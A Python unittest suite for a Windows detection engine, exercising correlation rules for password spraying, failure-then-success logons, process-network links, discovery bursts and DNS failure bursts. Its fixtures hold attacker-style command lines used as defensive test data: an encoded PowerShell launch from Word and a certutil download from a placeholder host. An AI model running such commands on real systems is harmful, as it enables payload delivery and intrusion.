import logging
import os
import sys
import tempfile
import unittest
from datetime import datetime, timedelta, timezone

sys.path.insert(0, os.path.abspath(os.path.join(os.path.dirname(__file__), "..")))

from core.agent_identity import AgentIdentity
from detection.correlation import (
    AuthenticationFailureSuccessRule,
    CorrelationStateStore,
    DiscoveryBurstRule,
    DnsFailureBurstRule,
    PasswordSprayRule,
    ProcessNetworkCorrelationRule,
)
from detection.detector import DetectionEngine
from normalizer.windows_event_normalizer import WindowsEventNormalizer
from output.builder import DetectionEventBuilder
from transport.filter import ImportantEventFilter


def _ts(offset_sec: float = 0.0) -> str:
    base = datetime.now(timezone.utc) - timedelta(seconds=300)
    return (base + timedelta(seconds=offset_sec)).isoformat().replace("+00:00", "Z")


class TestW5BStatefulCorrelation(unittest.TestCase):
    @classmethod
    def setUpClass(cls):
        cls.logger = logging.getLogger("TestW5B")
        cls.temp_dir = tempfile.TemporaryDirectory()
        cls.identity = AgentIdentity(data_dir=cls.temp_dir.name)
        cls.normalizer = WindowsEventNormalizer(cls.identity, cls.logger)

    @classmethod
    def tearDownClass(cls):
        cls.temp_dir.cleanup()

    def _norm_auth(self, rec_id: int, eid: int, offset: float, user: str, src_ip: str, logon_type: int = 3, host: str = "WIN-LAB-01", epoch: int = 1, domain: str = "CORP"):
        raw = {
            "record_id": rec_id,
            "event_id": eid,
            "timestamp": _ts(offset),
            "provider": "Microsoft-Windows-Security-Auditing",
            "channel": "Security",
            "computer": host,
            "target_user": user,
            "target_domain": domain,
            "source_ip": src_ip,
            "logon_type": logon_type,
        }
        return self.normalizer.normalize(raw, log_name="Security", epoch=epoch)

    # ------------------------------------------------------------------
    # 1. Authentication: PasswordSprayRule & AuthenticationFailureSuccessRule
    # ------------------------------------------------------------------

    def test_password_spray_distinct_accounts_vs_single_account_and_boundaries(self):
        rule = PasswordSprayRule(window_seconds=300, min_distinct_accounts=3, min_failures=3, detector_version="1.1.0")

        # Repeated failures against ONE account must NOT trigger PasswordSprayRule
        for i in range(5):
            ev = self._norm_auth(100 + i, 4625, i * 2, "alice", "198.51.100.10")
            self.assertIsNone(rule.evaluate(ev))

        # Different source addresses (1 per IP) must NOT trigger
        for i, ip in enumerate(["198.51.100.21", "198.51.100.22"]):
            self.assertIsNone(rule.evaluate(self._norm_auth(200 + i, 4625, 20 + i, f"u{i}", ip)))

        # Different hosts must NOT merge
        self.assertIsNone(rule.evaluate(self._norm_auth(300, 4625, 30, "bob", "203.0.113.50", host="HOST-A")))
        self.assertIsNone(rule.evaluate(self._norm_auth(301, 4625, 31, "carol", "203.0.113.50", host="HOST-B")))

        # Missing/ambiguous account identity rejected
        ev_ambig = self._norm_auth(350, 4625, 35, "", "203.0.113.55", domain="")
        self.assertIsNone(rule.evaluate(ev_ambig))

        # Valid spray across 3 distinct accounts from same IP & host
        self.assertIsNone(rule.evaluate(self._norm_auth(401, 4625, 40, "user1", "203.0.113.99")))
        self.assertIsNone(rule.evaluate(self._norm_auth(402, 4625, 45, "user2", "203.0.113.99")))
        # Duplicate event_id suppressed
        self.assertIsNone(rule.evaluate(self._norm_auth(402, 4625, 45, "user2", "203.0.113.99")))
        res = rule.evaluate(self._norm_auth(403, 4625, 50, "user3", "203.0.113.99"))
        self.assertIsNotNone(res)
        self.assertEqual(res.detection_type, "windows_password_spray")
        self.assertEqual(res.severity, "high")
        self.assertEqual(res.evidence["distinct_entity_count"], 3)

        # Cooldown suppresses immediate 4th account alert
        self.assertIsNone(rule.evaluate(self._norm_auth(404, 4625, 55, "user4", "203.0.113.99")))

    def test_auth_failure_followed_by_success_and_causal_guards(self):
        rule = AuthenticationFailureSuccessRule(failure_window_seconds=300, min_failures=3, max_success_delay_seconds=120, detector_version="1.1.0")

        # Success BEFORE failures must NOT correlate
        self.assertIsNone(rule.evaluate(self._norm_auth(500, 4624, 10, "alice", "198.51.100.5")))

        # 3 failures
        for i in range(3):
            self.assertIsNone(rule.evaluate(self._norm_auth(501 + i, 4625, 20 + i, "alice", "198.51.100.5")))

        # Account mismatch & source mismatch must NOT trigger
        self.assertIsNone(rule.evaluate(self._norm_auth(510, 4624, 30, "bob", "198.51.100.5")))
        self.assertIsNone(rule.evaluate(self._norm_auth(511, 4624, 31, "alice", "198.51.100.99")))

        # Valid matching success within delay
        res = rule.evaluate(self._norm_auth(512, 4624, 35, "alice", "198.51.100.5"))
        self.assertIsNotNone(res)
        self.assertEqual(res.detection_type, "windows_auth_failure_success")
        self.assertEqual(res.severity, "medium")
        self.assertEqual(res.confidence, 0.75)
        self.assertEqual(len(res.evidence["failure_event_ids"]), 3)

        # Outside max_success_delay_seconds window
        rule.reset_state()
        for i in range(3):
            rule.evaluate(self._norm_auth(601 + i, 4625, 10 + i, "dave", "198.51.100.8"))
        self.assertIsNone(rule.evaluate(self._norm_auth(610, 4624, 200, "dave", "198.51.100.8")))

    # ------------------------------------------------------------------
    # 2. Process & Network: ProcessNetworkCorrelationRule
    # ------------------------------------------------------------------

    def _norm_sysmon(self, rec_id: int, eid: int, offset: float, pguid: str, host: str = "WIN-LAB-01", **kwargs):
        raw = {
            "record_id": rec_id,
            "event_id": eid,
            "timestamp": _ts(offset),
            "provider": "Microsoft-Windows-Sysmon",
            "channel": "Microsoft-Windows-Sysmon/Operational",
            "computer": host,
            "process_guid": pguid,
            **kwargs,
        }
        return self.normalizer.normalize(raw, log_name="Microsoft-Windows-Sysmon/Operational", epoch=1)

    def test_process_network_guid_isolation_and_out_of_order_pending(self):
        rule = ProcessNetworkCorrelationRule(correlation_window_seconds=300, pending_ttl_seconds=60, detector_version="1.1.0")

        # 1. Process before network (ordered)
        p1 = self._norm_sysmon(
            701, 1, 10, "{AAAA-1111}",
            process_name="C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe",
            parent_process_name="winword.exe",
            command_line="powershell.exe -enc SQBFAFgA",
            utc_time="2026-12-17 10:00:00.000",
        )
        self.assertIsNone(rule.evaluate(p1))

        # Different process_guid with same PID must NOT match; missing process_guid ignored
        n_missing = self._norm_sysmon(702, 3, 12, "", process_id=4444, initiated=True, destination_ip="203.0.113.10", destination_port=443)
        self.assertIsNone(rule.evaluate(n_missing))
        n_other_guid = self._norm_sysmon(703, 3, 13, "{BBBB-2222}", process_id=4444, initiated=True, destination_ip="203.0.113.10", destination_port=443)
        self.assertIsNone(rule.evaluate(n_other_guid))

        # Exact GUID match on same host emits detection
        n_match = self._norm_sysmon(704, 3, 15, "{AAAA-1111}", process_id=4444, initiated=True, destination_ip="203.0.113.10", destination_port=443)
        res = rule.evaluate(n_match)
        self.assertIsNotNone(res)
        self.assertEqual(res.detection_type, "windows_process_network_correlation")
        self.assertEqual(res.severity, "high")

        # 2. Network arriving BEFORE process creation (pending buffer)
        n_early = self._norm_sysmon(710, 3, 35, "{CCCC-3333}", initiated=True, destination_ip="198.51.100.44", destination_port=8443)
        self.assertIsNone(rule.evaluate(n_early))
        p_late = self._norm_sysmon(
            711, 1, 30, "{CCCC-3333}",
            process_name="C:\\Windows\\System32\\certutil.exe",
            command_line="certutil.exe -urlcache -f http://example.invalid/a.bin",
        )
        res_ooo = rule.evaluate(p_late)
        self.assertIsNotNone(res_ooo)
        self.assertEqual(res_ooo.evidence["process_guid"], "{CCCC-3333}")

        # 3. Benign administrative process without suspicious context must NOT alert
        p_benign = self._norm_sysmon(720, 1, 40, "{DDDD-4444}", process_name="C:\\Windows\\System32\\svchost.exe", command_line="svchost.exe -k netsvcs")
        n_benign = self._norm_sysmon(721, 3, 41, "{DDDD-4444}", initiated=True, destination_ip="198.51.100.1", destination_port=443)
        self.assertIsNone(rule.evaluate(p_benign))
        self.assertIsNone(rule.evaluate(n_benign))

    # ------------------------------------------------------------------
    # 3. Discovery & DNS Failure Bursts
    # ------------------------------------------------------------------

    def test_discovery_burst_distinct_categories_and_context_binding(self):
        rule = DiscoveryBurstRule(window_seconds=120, min_distinct_categories=3, detector_version="1.1.0")

        # Repeated identical command must NOT trigger
        for i in range(4):
            ev = self.normalizer.normalize(
                {
                    "record_id": 800 + i,
                    "event_id": 4688,
                    "timestamp": _ts(10 + i),
                    "provider": "Microsoft-Windows-Security-Auditing",
                    "channel": "Security",
                    "command_line": "whoami.exe /all",
                    "subject_logon_id": "0x1234",
                },
                log_name="Security",
                epoch=1,
            )
            self.assertIsNone(rule.evaluate(ev))

        # Unrelated logon_id on same host must NOT merge
        cmds = [
            ("whoami.exe /all", "0xaaaa"),
            ("systeminfo.exe", "0xbbbb"),
            ("ipconfig.exe /all", "0xcccc"),
        ]
        for idx, (cmd, lid) in enumerate(cmds):
            ev = self.normalizer.normalize(
                {
                    "record_id": 820 + idx,
                    "event_id": 4688,
                    "timestamp": _ts(20 + idx),
                    "provider": "Microsoft-Windows-Security-Auditing",
                    "channel": "Security",
                    "command_line": cmd,
                    "subject_logon_id": lid,
                },
                log_name="Security",
                epoch=1,
            )
            self.assertIsNone(rule.evaluate(ev))

        # 3 distinct categories under same parent_process_guid
        for idx, cmd in enumerate(["whoami.exe", "systeminfo.exe", "tasklist.exe"]):
            ev = self._norm_sysmon(
                840 + idx, 1, 30 + idx, f"{{DISC-{idx}}}",
                parent_process_guid="{PARENT-GUID-1}",
                command_line=cmd,
            )
            res = rule.evaluate(ev)
            if idx < 2:
                self.assertIsNone(res)
            else:
                self.assertIsNotNone(res)
                self.assertEqual(res.detection_type, "windows_discovery_burst")
                self.assertEqual(res.evidence["distinct_entity_count"], 3)

    def test_dns_failure_burst_status_semantics_and_dedup(self):
        rule = DnsFailureBurstRule(window_seconds=120, min_distinct_queries=5, min_failures=5, detector_version="1.1.0")

        # Successful (0) and missing status ignored
        self.assertIsNone(rule.evaluate(self._norm_sysmon(900, 22, 10, "{DNS-1}", query_name="ok.example.com", query_status=0)))
        self.assertIsNone(rule.evaluate(self._norm_sysmon(901, 22, 11, "{DNS-1}", query_name="miss.example.com")))

        # 3 NXDOMAIN (9003) + 2 other DNS errors (9002) -> burst with separated counts
        statuses = [9003, 9003, 9003, 9002, 9002]
        res = None
        for idx, st in enumerate(statuses):
            ev = self._norm_sysmon(910 + idx, 22, 20 + idx, "{DNS-1}", query_name=f"q{idx}.lab.invalid", query_status=st)
            res = rule.evaluate(ev)
        self.assertIsNotNone(res)
        self.assertEqual(res.detection_type, "windows_dns_failure_burst")
        self.assertEqual(res.evidence["nxdomain_count"], 3)
        self.assertEqual(res.evidence["other_error_count"], 2)

    # ------------------------------------------------------------------
    # 4. State Bounds, Epoch Gaps, Future Skew & Deterministic Identity
    # ------------------------------------------------------------------

    def test_state_bounds_future_rejection_epoch_gap_and_determinism(self):
        store = CorrelationStateStore(max_groups=2, max_observations_per_group=3, max_total_observations=5, max_lateness_seconds=60.0)
        now = datetime.now(timezone.utc)
        ok_future, reason = store.validate_event_time(now + timedelta(seconds=300), wall_now=now)
        self.assertFalse(ok_future)
        self.assertEqual(reason, "FUTURE_TIMESTAMP_REJECTED")

        # Deterministic correlation_id across replays & revision change on threshold change
        r_a = PasswordSprayRule(min_distinct_accounts=3, detector_version="1.1.0")
        r_b = PasswordSprayRule(min_distinct_accounts=3, detector_version="1.1.0")
        r_c = PasswordSprayRule(min_distinct_accounts=4, detector_version="1.1.0")
        self.assertEqual(r_a.get_rules_digest(), r_b.get_rules_digest())
        self.assertNotEqual(r_a.get_rules_digest(), r_c.get_rules_digest())

        events = [self._norm_auth(950 + i, 4625, 10 + i, f"acct{i}", "203.0.113.77", epoch=1) for i in range(3)]
        res_a = [r_a.evaluate(e) for e in events][-1]
        res_b = [r_b.evaluate(e) for e in events][-1]
        self.assertEqual(res_a.evidence["correlation_id"], res_b.evidence["correlation_id"])

        det_a = DetectionEventBuilder.build(events[-1], res_a)
        det_b = DetectionEventBuilder.build(events[-1], res_b)
        self.assertEqual(det_a.detection_event_id, det_b.detection_event_id)

        # Epoch change invalidates pre-epoch state (must not correlate across epoch 1 -> 2)
        r_epoch = PasswordSprayRule(min_distinct_accounts=3, detector_version="1.1.0")
        self.assertIsNone(r_epoch.evaluate(self._norm_auth(970, 4625, 10, "e1", "203.0.113.88", epoch=1)))
        self.assertIsNone(r_epoch.evaluate(self._norm_auth(971, 4625, 11, "e2", "203.0.113.88", epoch=1)))
        self.assertIsNone(r_epoch.evaluate(self._norm_auth(972, 4625, 12, "e3", "203.0.113.88", epoch=2)))

        # Engine integration + ImportantEventFilter check
        engine = DetectionEngine(self.logger, detector_version="1.1.0", ml_mode="disabled")
        self.assertEqual(len(engine.rules), 15)
        self.assertTrue(ImportantEventFilter.should_forward({"severity": "high", "confidence": 0.85}))
        self.assertFalse(ImportantEventFilter.should_forward({"severity": "medium", "confidence": 0.78}))


if __name__ == "__main__":
    unittest.main()
